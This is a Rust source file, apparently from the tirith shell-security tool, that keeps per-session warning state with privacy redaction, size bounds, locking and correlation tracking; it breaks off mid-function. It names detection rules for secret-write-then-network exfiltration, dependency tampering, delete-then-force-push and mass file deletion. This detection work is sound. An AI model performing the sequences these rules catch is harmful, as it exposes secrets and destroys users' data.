//! Per-session warning accumulator: tracks warnings across commands within a
//! shell session so escalation rules can detect repeated suspicious behavior.
//!
//! State is JSON at `state_dir()/sessions/{session_id}.json`. All I/O is
//! best-effort: failures never alter the verdict or panic.

use std::collections::{BTreeMap, VecDeque};
use std::fmt;
use std::fs::{self, OpenOptions};
use std::io::Write;
use std::path::{Path, PathBuf};

use fs2::FileExt;
use jiff::{SignedDuration, Timestamp};
use serde::de::Error as _;
use serde::{Deserialize, Deserializer, Serialize, Serializer};

use crate::execution_state::SessionTimes;
use crate::utc;
use crate::verdict::{Evidence, Finding};

/// Maximum warning events retained per session.
pub(crate) const MAX_EVENTS: usize = 100;
/// Maximum escalation events retained per session.
pub(crate) const MAX_ESCALATION_EVENTS: usize = 20;
/// Maximum hidden events retained per session.
const MAX_HIDDEN_EVENTS: usize = 50;
/// W7: maximum typed events retained per session for cross-event correlation.
pub(crate) const MAX_TYPED_EVENTS: usize = 200;
/// W7: pathological-growth BACKSTOP for surfaced-correlation signatures. The
/// primary eviction is now lockstep with the event window (a marker is dropped
/// only once none of its source timestamps remain among the live `typed_events`;
/// see [`correlate_session`]), so this cap is a safety ceiling, NOT the dedup
/// boundary. It is sized well above the number of distinct correlations a
/// [`MAX_TYPED_EVENTS`]-event window can produce so it never evicts a marker whose
/// source events are still in-window (which would let the same hit re-emit).
pub(crate) const MAX_SURFACED_CORRELATIONS: usize = MAX_TYPED_EVENTS * 4;
const MAX_COOLDOWNS: usize = 512;
const MAX_WARNING_DOMAINS: usize = 32;
const MAX_TIMESTAMP_BYTES: usize = 64;
const MAX_RULE_ID_BYTES: usize = 128;
const MAX_SEVERITY_BYTES: usize = 32;
const MAX_TITLE_BYTES: usize = 120;
const MAX_COMMAND_PREVIEW_BYTES: usize = 120;
const MAX_DOMAIN_BYTES: usize = 255;
const MAX_COOLDOWN_KEY_BYTES: usize = 512;
const MAX_COOLDOWN_VALUE_BYTES: usize = 64;
const MAX_CORRELATION_SIGNATURE_BYTES: usize = 512;
const MAX_CORRELATION_SOURCES: usize = 4;
const PRIVACY_REDACTED_SESSION_ID: &str = "privacy-redacted";
const PRIVACY_UNSAFE_SESSION_DIAGNOSTIC: &str =
    "tirith: session: refusing privacy-unsafe session identity";

/// Per-session warning accumulator.
#[derive(Clone)]
pub struct SessionWarnings {
    pub session_id: String,
    pub session_start: String,
    pub total_warnings: u32,
    /// Aggregate hidden findings (for backward compat / quick total).
    pub hidden_findings: u32,
    /// Hidden findings broken down by severity (recorded at detection time).
    pub hidden_low: u32,
    pub hidden_info: u32,
    pub events: VecDeque<WarningEvent>,
    /// Escalation events: records when an escalation rule fired, scoped per
    /// (rule_id, domain) key. Used for cooldown matching.
    pub escalation_events: VecDeque<EscalationEvent>,
    /// Findings hidden by paranoia filtering, for `tirith warnings --hidden`.
    pub hidden_events: VecDeque<HiddenEvent>,
    /// W6 — per-rule suppression cooldowns: `rule_key -> expires_at` (RFC3339).
    /// Session-backed so one-shot CLI / hook processes honor a cooldown that an
    /// earlier invocation started.
    pub cooldowns: std::collections::BTreeMap<String, String>,
    /// W7: bounded ring of typed events for cross-event correlation. Recorded
    /// only after the caller confirms execution (and only for security-relevant
    /// signals); pre-execution checks use a provisional, non-persisted event view.
    /// Off the hot path; capped to [`MAX_TYPED_EVENTS`].
    pub typed_events: VecDeque<crate::event_buffer::TypedEvent>,
    /// Next stable sequence for a confirmed typed event. Zero is accepted only
    /// while loading legacy state and is repaired before use.
    pub next_typed_event_sequence: u64,
    /// W7: signatures of correlation hits already added to session warning
    /// presentation/accounting, so a hit whose A-then-B pair (or delete burst) is
    /// still inside its window is counted there exactly once. Enforcement ignores
    /// this de-dup set and evaluates every provisional attempt. Expired in LOCKSTEP
    /// with the event window:
    /// a signature is retained while ANY of its source event timestamps remain among
    /// the live [`typed_events`](Self::typed_events), and dropped once they have all
    /// aged out (see [`correlate_session`]). [`MAX_SURFACED_CORRELATIONS`] is only a
    /// pathological-growth backstop, not the dedup boundary.
    pub surfaced_correlations: VecDeque<String>,
}

/// A single warning event within a session.
#[derive(Clone, PartialEq, Eq)]
pub struct WarningEvent {
    pub timestamp: String,
    pub rule_id: String,
    pub severity: String,
    pub title: String,
    pub command_redacted: String,
    pub domains: Vec<String>,
}

/// Records when an escalation rule fired, for cooldown scoping. `rule_id` is the
/// crossing rule or `"*"` for aggregate; `domain` is set only for
/// `domain_scoped` rules (one domain's escalation doesn't cool down others).
#[derive(Clone, PartialEq, Eq)]
pub struct EscalationEvent {
    pub timestamp: String,
    pub rule_id: String,
    pub domain: Option<String>,
}

/// A finding that was hidden by paranoia filtering (recorded for `tirith warnings --hidden`).
#[derive(Clone)]
pub struct HiddenEvent {
    pub timestamp: String,
    pub rule_id: String,
    pub severity: String,
    pub title: String,
    pub command_redacted: String,
}

#[derive(Serialize, Deserialize)]
#[serde(rename = "SessionWarnings")]
struct SessionWarningsWire {
    session_id: String,
    session_start: String,
    total_warnings: u32,
    #[serde(default)]
    hidden_findings: u32,
    #[serde(default)]
    hidden_low: u32,
    #[serde(default)]
    hidden_info: u32,
    events: VecDeque<WarningEvent>,
    #[serde(default)]
    escalation_events: VecDeque<EscalationEvent>,
    #[serde(default)]
    hidden_events: VecDeque<HiddenEvent>,
    #[serde(default)]
    cooldowns: BTreeMap<String, String>,
    #[serde(default)]
    typed_events: VecDeque<crate::event_buffer::TypedEvent>,
    #[serde(default)]
    next_typed_event_sequence: u64,
    #[serde(default)]
    surfaced_correlations: VecDeque<String>,
}

#[derive(Serialize, Deserialize)]
#[serde(rename = "WarningEvent")]
struct WarningEventWire {
    timestamp: String,
    rule_id: String,
    severity: String,
    title: String,
    command_redacted: String,
    domains: Vec<String>,
}

#[derive(Serialize, Deserialize)]
#[serde(rename = "EscalationEvent")]
struct EscalationEventWire {
    timestamp: String,
    rule_id: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    domain: Option<String>,
}

#[derive(Serialize, Deserialize)]
#[serde(rename = "HiddenEvent")]
struct HiddenEventWire {
    timestamp: String,
    rule_id: String,
    severity: String,
    title: String,
    command_redacted: String,
}

impl From<SessionWarningsWire> for SessionWarnings {
    fn from(wire: SessionWarningsWire) -> Self {
        Self {
            session_id: wire.session_id,
            session_start: wire.session_start,
            total_warnings: wire.total_warnings,
            hidden_findings: wire.hidden_findings,
            hidden_low: wire.hidden_low,
            hidden_info: wire.hidden_info,
            events: wire.events,
            escalation_events: wire.escalation_events,
            hidden_events: wire.hidden_events,
            cooldowns: wire.cooldowns,
            typed_events: wire.typed_events,
            next_typed_event_sequence: wire.next_typed_event_sequence,
            surfaced_correlations: wire.surfaced_correlations,
        }
    }
}

impl From<SessionWarnings> for SessionWarningsWire {
    fn from(session: SessionWarnings) -> Self {
        Self {
            session_id: session.session_id,
            session_start: session.session_start,
            total_warnings: session.total_warnings,
            hidden_findings: session.hidden_findings,
            hidden_low: session.hidden_low,
            hidden_info: session.hidden_info,
            events: session.events,
            escalation_events: session.escalation_events,
            hidden_events: session.hidden_events,
            cooldowns: session.cooldowns,
            typed_events: session.typed_events,
            next_typed_event_sequence: session.next_typed_event_sequence,
            surfaced_correlations: session.surfaced_correlations,
        }
    }
}

impl From<WarningEventWire> for WarningEvent {
    fn from(wire: WarningEventWire) -> Self {
        Self {
            timestamp: wire.timestamp,
            rule_id: wire.rule_id,
            severity: wire.severity,
            title: wire.title,
            command_redacted: wire.command_redacted,
            domains: wire.domains,
        }
    }
}

impl From<WarningEvent> for WarningEventWire {
    fn from(event: WarningEvent) -> Self {
        Self {
            timestamp: event.timestamp,
            rule_id: event.rule_id,
            severity: event.severity,
            title: event.title,
            command_redacted: event.command_redacted,
            domains: event.domains,
        }
    }
}

impl From<EscalationEventWire> for EscalationEvent {
    fn from(wire: EscalationEventWire) -> Self {
        Self {
            timestamp: wire.timestamp,
            rule_id: wire.rule_id,
            domain: wire.domain,
        }
    }
}

impl From<EscalationEvent> for EscalationEventWire {
    fn from(event: EscalationEvent) -> Self {
        Self {
            timestamp: event.timestamp,
            rule_id: event.rule_id,
            domain: event.domain,
        }
    }
}

impl From<HiddenEventWire> for HiddenEvent {
    fn from(wire: HiddenEventWire) -> Self {
        Self {
            timestamp: wire.timestamp,
            rule_id: wire.rule_id,
            severity: wire.severity,
            title: wire.title,
            command_redacted: wire.command_redacted,
        }
    }
}

impl From<HiddenEvent> for HiddenEventWire {
    fn from(event: HiddenEvent) -> Self {
        Self {
            timestamp: event.timestamp,
            rule_id: event.rule_id,
            severity: event.severity,
            title: event.title,
            command_redacted: event.command_redacted,
        }
    }
}

fn privacy_project_bounded_text(value: &str, max_bytes: usize) -> String {
    let projected = crate::redact::privacy_project_durable_text(value);
    let projected = crate::mcp::output_filter::sanitize_for_display(&projected);
    crate::util::truncate_bytes(&projected, max_bytes)
}

fn privacy_project_domain(value: &str) -> String {
    crate::util::truncate_bytes(
        &crate::event_buffer::privacy_project_endpoint(value).to_lowercase(),
        MAX_DOMAIN_BYTES,
    )
}

fn privacy_project_session_id(value: &str) -> String {
    if crate::session::is_valid_session_id(value) {
        value.to_string()
    } else {
        PRIVACY_REDACTED_SESSION_ID.to_string()
    }
}

fn privacy_project_warning_event(event: &mut WarningEvent) {
    event.timestamp = privacy_project_bounded_text(&event.timestamp, MAX_TIMESTAMP_BYTES);
    event.rule_id = privacy_project_bounded_text(&event.rule_id, MAX_RULE_ID_BYTES);
    event.severity = privacy_project_bounded_text(&event.severity, MAX_SEVERITY_BYTES);
    event.title = privacy_project_bounded_text(&event.title, MAX_TITLE_BYTES);
    event.command_redacted =
        privacy_project_bounded_text(&event.command_redacted, MAX_COMMAND_PREVIEW_BYTES);
    event.domains = std::mem::take(&mut event.domains)
        .into_iter()
        .map(|domain| privacy_project_domain(&domain))
        .filter(|domain| !domain.is_empty())
        .collect();
    event.domains.sort();
    event.domains.dedup();
    event.domains.truncate(MAX_WARNING_DOMAINS);
}

fn privacy_project_escalation_event(event: &mut EscalationEvent) {
    event.timestamp = privacy_project_bounded_text(&event.timestamp, MAX_TIMESTAMP_BYTES);
    event.rule_id = privacy_project_bounded_text(&event.rule_id, MAX_RULE_ID_BYTES);
    event.domain = event
        .domain
        .take()
        .map(|domain| privacy_project_domain(&domain));
}

fn privacy_project_hidden_event(event: &mut HiddenEvent) {
    event.timestamp = privacy_project_bounded_text(&event.timestamp, MAX_TIMESTAMP_BYTES);
    event.rule_id = privacy_project_bounded_text(&event.rule_id, MAX_RULE_ID_BYTES);
    event.severity = privacy_project_bounded_text(&event.severity, MAX_SEVERITY_BYTES);
    event.title = privacy_project_bounded_text(&event.title, MAX_TITLE_BYTES);
    event.command_redacted =
        privacy_project_bounded_text(&event.command_redacted, MAX_COMMAND_PREVIEW_BYTES);
}

fn validate_warning_event_input(event: &WarningEvent) -> Result<(), &'static str> {
    let projected_rule = privacy_project_bounded_text(&event.rule_id, MAX_RULE_ID_BYTES);
    if event.timestamp.len() > MAX_TIMESTAMP_BYTES
        || event.rule_id.is_empty()
        || projected_rule.is_empty()
        || event.rule_id.len() > MAX_RULE_ID_BYTES
        || event.severity.len() > MAX_SEVERITY_BYTES
        || event.title.len() > MAX_TITLE_BYTES
        || event.command_redacted.len() > MAX_COMMAND_PREVIEW_BYTES
        || event.domains.len() > MAX_WARNING_DOMAINS
        || event
            .domains
            .iter()
            .any(|domain| domain.len() > MAX_DOMAIN_BYTES)
    {
        Err("warning event exceeds its public semantic bounds")
    } else {
        Ok(())
    }
}

fn validate_escalation_event_input(event: &EscalationEvent) -> Result<(), &'static str> {
    let projected_rule = privacy_project_bounded_text(&event.rule_id, MAX_RULE_ID_BYTES);
    if event.timestamp.len() > MAX_TIMESTAMP_BYTES
        || event.rule_id.is_empty()
        || projected_rule.is_empty()
        || event.rule_id.len() > MAX_RULE_ID_BYTES
        || event
            .domain
            .as_ref()
            .is_some_and(|domain| domain.len() > MAX_DOMAIN_BYTES)
    {
        Err("escalation event exceeds its public semantic bounds")
    } else {
        Ok(())
    }
}

fn validate_hidden_event_input(event: &HiddenEvent) -> Result<(), &'static str> {
    let projected_rule = privacy_project_bounded_text(&event.rule_id, MAX_RULE_ID_BYTES);
    if event.timestamp.len() > MAX_TIMESTAMP_BYTES
        || event.rule_id.is_empty()
        || projected_rule.is_empty()
        || event.rule_id.len() > MAX_RULE_ID_BYTES
        || event.severity.len() > MAX_SEVERITY_BYTES
        || event.title.len() > MAX_TITLE_BYTES
        || event.command_redacted.len() > MAX_COMMAND_PREVIEW_BYTES
    {
        Err("hidden event exceeds its public semantic bounds")
    } else {
        Ok(())
    }
}

#[derive(Clone)]
struct EventIdentityProjection {
    sequence: u64,
    old_id: String,
    new_id: String,
    old_timestamp: String,
    new_timestamp: String,
}

fn privacy_project_correlation_signature(
    signature: &str,
    events: &VecDeque<crate::event_buffer::TypedEvent>,
    identities: &[EventIdentityProjection],
) -> Option<String> {
    if signature.is_empty() || signature.len() > MAX_CORRELATION_SIGNATURE_BYTES {
        return None;
    }
    if privacy_project_bounded_text(signature, MAX_CORRELATION_SIGNATURE_BYTES) != signature {
        return None;
    }
    let mut parts = signature.split('|');
    let rule = parts.next()?;
    if !matches!(
        rule,
        "SecretWriteThenNetwork"
            | "DependencyChangeThenNetwork"
            | "DeleteThenForcePush"
            | "MassFileDeletion"
    ) {
        return None;
    }

    let mut rebuilt = rule.to_string();
    let mut source_count = 0usize;
    for part in parts {
        source_count += 1;
        if source_count > MAX_CORRELATION_SOURCES {
            return None;
        }
        rebuilt.push('|');
        if let Some(encoded) = part.strip_prefix("e:") {
            let (event_id, sequence) = encoded.rsplit_once(':')?;
            let sequence = sequence.parse::<u64>().ok()?;
            let current = identities.iter().find(|identity| {
                identity.sequence == sequence && identity.old_id.as_str() == event_id
            });
            let event_id = current.map_or(event_id, |identity| identity.new_id.as_str());
            if event_id.is_empty()
                || !events
                    .iter()
                    .any(|event| event.sequence == sequence && event.event_id == event_id)
            {
                return None;
            }
            rebuilt.push_str("e:");
            rebuilt.push_str(event_id);
            rebuilt.push(':');
            rebuilt.push_str(&sequence.to_string());
        } else {
            let prefix = if part.starts_with("t:") { "t:" } else { "" };
            let timestamp = part.strip_prefix("t:").unwrap_or(part);
            let timestamp = identities
                .iter()
                .find(|identity| identity.old_timestamp == timestamp)
                .map_or(timestamp, |identity| identity.new_timestamp.as_str());
            if !events.iter().any(|event| event.timestamp == timestamp) {
                return None;
            }
            rebuilt.push_str(prefix);
            rebuilt.push_str(timestamp);
        }
    }
    (source_count > 0 && rebuilt.len() <= MAX_CORRELATION_SIGNATURE_BYTES).then_some(rebuilt)
}

/// Project the complete public/persisted session graph. This is idempotent and
/// runs at every direct serde/debug boundary as well as after a locked mutation,
/// immediately before persistence.
fn privacy_project_session_state(session: &mut SessionWarnings) {
    session.session_id = privacy_project_session_id(&session.session_id);
    session.session_start = privacy_project_bounded_text(&session.session_start, 64);

    for event in &mut session.events {
        privacy_project_warning_event(event);
    }
    while session.events.len() > MAX_EVENTS {
        session.events.pop_front();
    }
    for event in &mut session.escalation_events {
        privacy_project_escalation_event(event);
    }
    while session.escalation_events.len() > MAX_ESCALATION_EVENTS {
        session.escalation_events.pop_front();
    }
    for event in &mut session.hidden_events {
        privacy_project_hidden_event(event);
    }
    while session.hidden_events.len() > MAX_HIDDEN_EVENTS {
        session.hidden_events.pop_front();
    }

    let mut cooldowns = BTreeMap::new();
    for (key, value) in std::mem::take(&mut session.cooldowns) {
        let (key, value) = crate::redact::privacy_project_durable_pair(&key, &value);
        let key = privacy_project_bounded_text(&key, MAX_COOLDOWN_KEY_BYTES);
        if key.is_empty() {
            continue;
        }
        let value = privacy_project_bounded_text(&value, MAX_COOLDOWN_VALUE_BYTES);
        cooldowns.insert(key, value);
        if cooldowns.len() >= MAX_COOLDOWNS {
            break;
        }
    }
    session.cooldowns = cooldowns;

    let mut identities = Vec::with_capacity(session.typed_events.len().min(MAX_TYPED_EVENTS));
    for event in &mut session.typed_events {
        let old_id = event.event_id.clone();
        let old_timestamp = event.timestamp.clone();
        crate::event_buffer::privacy_project_typed_event(event);
        if event.sequence == 0 {
            event.event_id.clear();
        } else {
            // Presentation state accepts an id only when it is reproducibly
            // derived from the current projected source. This prevents an
            // attacker-provided digest from becoming a durable oracle.
            event.event_id.clear();
            event.migrate_legacy_identity(&session.session_id, event.sequence);
        }
        identities.push(EventIdentityProjection {
            sequence: event.sequence,
            old_id,
            new_id: event.event_id.clone(),
            old_timestamp,
            new_timestamp: event.timestamp.clone(),
        });
    }
    while session.typed_events.len() > MAX_TYPED_EVENTS {
        session.typed_events.pop_front();
    }

    let mut correlations: VecDeque<String> = std::mem::take(&mut session.surfaced_correlations)
        .into_iter()
        .filter_map(|signature| {
            privacy_project_correlation_signature(&signature, &session.typed_events, &identities)
        })
        .collect();
    while correlations.len() > MAX_SURFACED_CORRELATIONS {
        correlations.pop_front();
    }
    session.surfaced_correlations = correlations;
}

impl Serialize for SessionWarnings {
    fn serialize<S>(&self, serializer: S) -> Result<S::Ok, S::Error>
    where
        S: Serializer,
    {
        let mut projected = self.clone();
        privacy_project_session_state(&mut projected);
        SessionWarningsWire::from(projected).serialize(serializer)
    }
}

impl<'de> Deserialize<'de> for SessionWarnings {
    fn deserialize<D>(deserializer: D) -> Result<Self, D::Error>
    where
        D: Deserializer<'de>,
    {
        let wire = SessionWarningsWire::deserialize(deserializer)?;
        let mut typed_sequences = std::collections::HashSet::new();
        let mut typed_ids = std::collections::HashSet::new();
        let duplicate_typed_identity = wire.typed_events.iter().any(|event| {
            (event.sequence != 0 && !typed_sequences.insert(event.sequence))
                || (!event.event_id.is_empty() && !typed_ids.insert(event.event_id.clone()))
        });
        if duplicate_typed_identity {
            return Err(D::Error::custom("duplicate typed event identity"));
        }
        if wire.session_id.is_empty()
            || wire.session_id.len() > 128
            || wire.session_start.len() > MAX_TIMESTAMP_BYTES
            || wire.events.len() > MAX_EVENTS
            || wire.escalation_events.len() > MAX_ESCALATION_EVENTS
            || wire.hidden_events.len() > MAX_HIDDEN_EVENTS
            || wire.cooldowns.len() > MAX_COOLDOWNS
            || wire.cooldowns.iter().any(|(key, value)| {
                key.is_empty()
                    || key.len() > MAX_COOLDOWN_KEY_BYTES
                    || value.len() > MAX_COOLDOWN_VALUE_BYTES
            })
            || wire.typed_events.len() > MAX_TYPED_EVENTS
            || wire.surfaced_correlations.len() > MAX_SURFACED_CORRELATIONS
            || wire.surfaced_correlations.iter().any(|signature| {
                signature.is_empty() || signature.len() > MAX_CORRELATION_SIGNATURE_BYTES
            })
        {
            return Err(D::Error::custom(
                "session warnings exceed their public semantic bounds",
            ));
        }
        let mut session = Self::from(wire);
        privacy_project_session_state(&mut session);
        Ok(session)
    }
}

impl fmt::Debug for SessionWarnings {
    fn fmt(&self, formatter: &mut fmt::Formatter<'_>) -> fmt::Result {
        let mut projected = self.clone();
        privacy_project_session_state(&mut projected);
        formatter
            .debug_struct("SessionWarnings")
            .field("session_id", &projected.session_id)
            .field("session_start", &projected.session_start)
            .field("total_warnings", &projected.total_warnings)
            .field("hidden_findings", &projected.hidden_findings)
            .field("hidden_low", &projected.hidden_low)
            .field("hidden_info", &projected.hidden_info)
            .field("events", &projected.events)
            .field("escalation_events", &projected.escalation_events)
            .field("hidden_events", &projected.hidden_events)
            .field("cooldowns", &projected.cooldowns)
            .field("typed_events", &projected.typed_events)
            .field(
                "next_typed_event_sequence",
                &projected.next_typed_event_sequence,
            )
            .field("surfaced_correlations", &projected.surfaced_correlations)
            .finish()
    }
}

macro_rules! privacy_projected_event_traits {
    ($event:ty, $wire:ty, $project:path, $validate:path, $name:literal, {$($field:ident),+ $(,)?}) => {
        impl Serialize for $event {
            fn serialize<S>(&self, serializer: S) -> Result<S::Ok, S::Error>
            where
                S: Serializer,
            {
                let mut projected = self.clone();
                $project(&mut projected);
                <$wire>::from(projected).serialize(serializer)
            }
        }

        impl<'de> Deserialize<'de> for $event {
            fn deserialize<D>(deserializer: D) -> Result<Self, D::Error>
            where
                D: Deserializer<'de>,
            {
                let mut event = Self::from(<$wire>::deserialize(deserializer)?);
                // Older Tirith versions could persist values beyond today's
                // public bounds. Apply the same privacy/bounds projection used
                // by every output boundary before validating, so one safely
                // recoverable legacy field cannot discard the entire session.
                // Irrecoverable semantics (for example a control-only rule id)
                // still fail validation after projection.
                $project(&mut event);
                $validate(&event).map_err(D::Error::custom)?;
                Ok(event)
            }
        }

        impl fmt::Debug for $event {
            fn fmt(&self, formatter: &mut fmt::Formatter<'_>) -> fmt::Result {
                let mut projected = self.clone();
                $project(&mut projected);
                formatter
                    .debug_struct($name)
                    $(.field(stringify!($field), &projected.$field))+
                    .finish()
            }
        }
    };
}

privacy_projected_event_traits!(
    WarningEvent,
    WarningEventWire,
    privacy_project_warning_event,
    validate_warning_event_input,
    "WarningEvent",
    {timestamp, rule_id, severity, title, command_redacted, domains}
);
privacy_projected_event_traits!(
    EscalationEvent,
    EscalationEventWire,
    privacy_project_escalation_event,
    validate_escalation_event_input,
    "EscalationEvent",
    {timestamp, rule_id, domain}
);
privacy_projected_event_traits!(
    HiddenEvent,
    HiddenEventWire,
    privacy_project_hidden_event,
    validate_hidden_event_input,
    "HiddenEvent",
    {timestamp, rule_id, severity, title, command_redacted}
);

impl SessionWarnings {
    /// Create a new empty accumulator.
    pub(crate) fn new(session_id: &str) -> Self {
        Self {
            session_id: session_id.to_string(),
            session_start: utc::rfc3339(Timestamp::now()),
            total_warnings: 0,
            hidden_findings: 0,
            hidden_low: 0,
            hidden_info: 0,
            events: VecDeque::new(),
            escalation_events: VecDeque::new(),
            hidden_events: VecDeque::new(),
            cooldowns: std::collections::BTreeMap::new(),
            typed_events: VecDeque::new(),
            next_typed_event_sequence: 1,
            surfaced_correlations: VecDeque::new(),
        }
    }

    /// Count events matching `rule_id` within the last `window_minutes`.
    pub fn count_by_rule(&self, rule_id: &str, window_minutes: u64) -> u32 {
        self.count_matching_at(Timestamp::now(), window_minutes, |e| e.rule_id == rule_id)
    }

    /// Count events matching both `rule_id` and `domain` within the window.
    pub fn count_by_rule_and_domain(
        &self,
        rule_id: &str,
        domain: &str,
        window_minutes: u64,
    ) -> u32 {
        let domain_lower = domain.to_lowercase();
        self.count_matching_at(Timestamp::now(), window_minutes, |e| {
            e.rule_id == rule_id && e.domains.iter().any(|d| d.to_lowercase() == domain_lower)
        })
    }

    /// Count all events within the window.
    pub fn count_all(&self, window_minutes: u64) -> u32 {
        self.count_matching_at(Timestamp::now(), window_minutes, |_| true)
    }

    /// The session reader preserves stored labels. Offsets and fractional
    /// precision can differ even when two labels denote the same instant.
    pub(crate) fn count_matching_at(
        &self,
        now: Timestamp,
        window_minutes: u64,
        matches: impl Fn(&WarningEvent) -> bool,
    ) -> u32 {
        let cutoff = cutoff_time(now, window_minutes);
        let mut legacy_cutoff = None;
        self.events
            .iter()
            .filter(|event| matches(event))
            .filter(|event| {
                if cutoff == Timestamp::MIN {
                    return true;
                }
                match utc::parse_rfc3339(&event.timestamp) {
                    Ok(time) => time >= cutoff,
                    // Best-effort history previously compared even undatable
                    // labels. Strict execution rejects them in session_times.
                    Err(_) => {
                        let label = legacy_cutoff.get_or_insert_with(|| utc::rfc3339(cutoff));
                        event.timestamp.as_str() >= label.as_str()
                    }
                }
            })
            .count()
            .min(u32::MAX as usize) as u32
    }

    /// Top rules by frequency (descending).
    pub fn top_rules(&self) -> Vec<(String, u32)> {
        let mut counts = std::collections::HashMap::<String, u32>::new();
        for e in &self.events {
            *counts.entry(e.rule_id.clone()).or_default() += 1;
        }
        let mut sorted: Vec<_> = counts.into_iter().collect();
        sorted.sort_by_key(|s| std::cmp::Reverse(s.1));
        sorted
    }
}

/// Inclusive lower bound; a window extending before the time range excludes nothing.
fn cutoff_time(now: Timestamp, window_minutes: u64) -> Timestamp {
    let window = SignedDuration::from_mins(window_minutes.min(u32::MAX as u64) as i64);
    now.checked_sub(window).unwrap_or(Timestamp::MIN)
}

/// Validate session_id and return the state file path.
///
/// Session IDs must be non-empty, <=128 chars, contain only `[a-zA-Z0-9_-]`,
/// and survive mandatory durable-secret projection unchanged. The shared
/// resolver predicate therefore prevents both traversal and secret-bearing
/// state/lock filenames.
pub fn session_state_path(session_id: &str) -> Option<PathBuf> {
    // repo-0339: one shared privacy-safe predicate with the session resolver, so
    // an ID the resolver accepted is always storable.
    if !crate::session::is_valid_session_id(session_id) {
        return None;
    }
    let state = crate::policy::state_dir()?;
    Some(state.join("sessions").join(format!("{session_id}.json")))
}

/// Path to the cross-process lock file guarding a session: `<session_id>.json.lock`.
///
/// A DEDICATED lock file (stable inode) is locked rather than the session JSON
/// itself, because [`with_session_locked`] now replaces the data file via an atomic
/// temp+rename. Locking the data file and then renaming over it would leave the
/// lock on the stale (old) inode, so a second writer could acquire the lock on the
/// new inode and clobber the first. Locking a separate file that is never renamed
/// keeps writers serialized across the whole read/modify/write while the rename
/// stays crash-atomic. Mirrors the pending store's `pending.json.lock`.
pub(crate) fn session_lock_path(session_id: &str) -> Option<PathBuf> {
    session_state_path(session_id).map(|p| {
        let mut name = p.file_name().unwrap_or_default().to_os_string();
        name.push(".lock");
        p.with_file_name(name)
    })
}

/// Upper bound on a session JSON we will read. A real session (bounded warning
/// events, cooldowns, and a 200-entry typed-event ring) is far smaller; the cap
/// bounds the read so a malicious or runaway file is not slurped, and pairs with the
/// regular-file + no-follow refusal in [`crate::util::read_text_no_follow_capped`].
pub(crate) const SESSION_FILE_READ_CAP: u64 = 8 * 1024 * 1024;

fn ensure_private_session_directory(directory: &Path) -> std::io::Result<()> {
    crate::util::create_dir_durable(directory)?;
    #[cfg(unix)]
    {
        use std::os::unix::fs::{MetadataExt as _, PermissionsExt as _};
        let metadata = fs::symlink_metadata(directory)?;
        if metadata.file_type().is_symlink() || !metadata.is_dir() {
            return Err(std::io::Error::other(
                "session state path is not a real directory",
            ));
        }
        if metadata.uid() != unsafe { libc::geteuid() } {
            return Err(std::io::Error::new(
                std::io::ErrorKind::PermissionDenied,
                "session state directory has the wrong owner",
            ));
        }
        if metadata.mode() & 0o077 != 0 {
            fs::set_permissions(directory, fs::Permissions::from_mode(0o700))?;
            crate::util::fsync_parent_dir(directory)?;
        }
    }
    Ok(())
}

/// Load session warnings from disk; a fresh (empty) accumulator on any error.
///
/// Reads via [`crate::util::read_text_no_follow_capped`] (the same helper the policy
/// and scan read paths use): O_NOFOLLOW refuses a symlinked session file, O_NONBLOCK
/// plus an fd-based regular-file check refuses a FIFO / device / socket (so a planted
/// non-regular file cannot hang `tirith warnings`), and a size cap refuses an
/// oversized file before any read. `with_session_locked` writes via an atomic
/// temp+rename, so a reader sees a complete old-or-new file and needs no shared lock
/// to avoid a transient empty state.
/// A read result for previews. Unlike the legacy runtime loader, errors do not
/// become apparently empty sessions and this API emits no raw diagnostics.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum SnapshotAvailability {
    Complete,
    Absent,
    Invalid,
    Unreadable,
    Unavailable,
}

pub struct SessionSnapshotRead {
    pub availability: SnapshotAvailability,
    pub session: Option<SessionWarnings>,
}

pub fn read_snapshot(session_id: &str) -> SessionSnapshotRead {
    if privacy_project_session_id(session_id) != session_id {
        return SessionSnapshotRead {
            availability: SnapshotAvailability::Invalid,
            session: None,
        };
    }
    let Some(path) = session_state_path(session_id) else {
        return SessionSnapshotRead {
            availability: SnapshotAvailability::Unavailable,
            session: None,
        };
    };
    read_snapshot_at(session_id, &path)
}

fn read_snapshot_at(session_id: &str, path: &std::path::Path) -> SessionSnapshotRead {
    let bytes = match crate::util::read_text_no_follow_capped(path, SESSION_FILE_READ_CAP) {
        Ok(bytes) => bytes,
        Err(crate::util::OpenRegularError::NotFound) => {
            return SessionSnapshotRead {
                availability: SnapshotAvailability::Absent,
                session: Some(SessionWarnings::new(session_id)),
            }
        }
        Err(_) => {
            return SessionSnapshotRead {
                availability: SnapshotAvailability::Unreadable,
                session: None,
            }
        }
    };
    match serde_json::from_slice::<SessionWarnings>(&bytes) {
        Ok(mut session) if session.session_id == session_id => {
            migrate_typed_event_identities(&mut session);
            SessionSnapshotRead {
                availability: SnapshotAvailability::Complete,
                session: Some(session),
            }
        }
        _ => SessionSnapshotRead {
            availability: SnapshotAvailability::Invalid,
            session: None,
        },
    }
}

#[cfg(test)]
mod snapshot_read_tests {
    use super::*;

    #[test]
    fn preview_session_read_distinguishes_absent_invalid_and_complete_without_writing() {
        let directory = tempfile::tempdir().unwrap();
        let path = directory.path().join("session.json");
        let absent = read_snapshot_at("preview", &path);
        assert_eq!(absent.availability, SnapshotAvailability::Absent);
        assert!(absent.session.is_some());
        assert!(!path.exists());

        std::fs::write(&path, b"broken-json").unwrap();
        let invalid = read_snapshot_at("preview", &path);
        assert_eq!(invalid.availability, SnapshotAvailability::Invalid);
        assert!(invalid.session.is_none());
        assert_eq!(std::fs::read(&path).unwrap(), b"broken-json");

        let original = serde_json::to_vec(&SessionWarnings::new("preview")).unwrap();
        std::fs::write(&path, &original).unwrap();
        let complete = read_snapshot_at("preview", &path);
        assert_eq!(complete.availability, SnapshotAvailability::Complete);
        assert_eq!(std::fs::read(&path).unwrap(), original);
        assert_eq!(
            read_snapshot_at("different", &path).availability,
            SnapshotAvailability::Invalid
        );
        assert_eq!(
            read_snapshot_at("preview", directory.path()).availability,
            SnapshotAvailability::Unreadable
        );
    }
}

pub fn load(session_id: &str) -> SessionWarnings {
    if privacy_project_session_id(session_id) != session_id {
        crate::audit::audit_diagnostic(PRIVACY_UNSAFE_SESSION_DIAGNOSTIC);
        return SessionWarnings::new(PRIVACY_REDACTED_SESSION_ID);
    }
    let path = match session_state_path(session_id) {
        Some(p) => p,
